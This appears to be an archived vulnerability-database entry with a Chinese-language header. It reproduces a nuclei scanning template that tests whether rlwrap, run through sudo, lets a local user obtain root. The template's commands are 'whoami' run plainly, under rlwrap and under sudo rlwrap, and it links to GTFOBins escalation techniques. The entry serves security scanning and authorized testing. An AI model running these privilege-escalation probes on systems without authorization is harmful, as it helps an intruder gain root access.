---
title: 'privesc-rlwrap: rlwrap - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: rlwrap
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rlwrap.yaml
biupoc_url: https://poc.biu.life/ti/dwhE6Y5ujfizhrYQ_dAUbm9QEywgqgafHzvZRRa3PE1y4yXWVYclBLvpuv3A1qif2PPZVS9YHOgRpxS09Rmk
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rlwrap.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/RoqueNight/Linux-Privilege-Escalation-Basics
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
- https://gtfobins.github.io/#+rlwrap
---

# privesc-rlwrap: rlwrap - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dwhE6Y5ujfizhrYQ_dAUbm9QEywgqgafHzvZRRa3PE1y4yXWVYclBLvpuv3A1qif2PPZVS9YHOgRpxS09Rmk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：rlwrap
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

rlwrap is a utility that provides readline functionality to commands that lack it, allowing for command-line editing and history capabilities. It is commonly used to enhance the user experience when working with command-line tools that do not have built-in readline support.

## PoC

```yaml
id: privesc-rlwrap

info:
  name: rlwrap - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    rlwrap is a utility that provides readline functionality to commands that lack it, allowing for command-line editing and history capabilities. It is commonly used to enhance the user experience when working with command-line tools that do not have built-in readline support.
  reference:
    - https://gtfobins.github.io/gtfobins/rlwrap/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,rlwrap,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      rlwrap whoami

  - engine:
      - sh
      - bash
    source: |
      sudo rlwrap whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100ddd43737e3e82eef31adf34c2b7c226475164dbbd8a534133a444fb4a79b3983022100f2cdeb52717c66b64bc42022ce9167df34c9feb6e9641f103c39c5cb3251ed1b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-rlwrap-rlwrap-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-rlwrap-rlwrap-privilege-escalation.yaml)


## 参考链接

- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rlwrap.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/RoqueNight/Linux-Privilege-Escalation-Basics
- https://github.com/gurkylee/Linux-Privilege-Escalation-Basics
- https://gtfobins.github.io/#+rlwrap
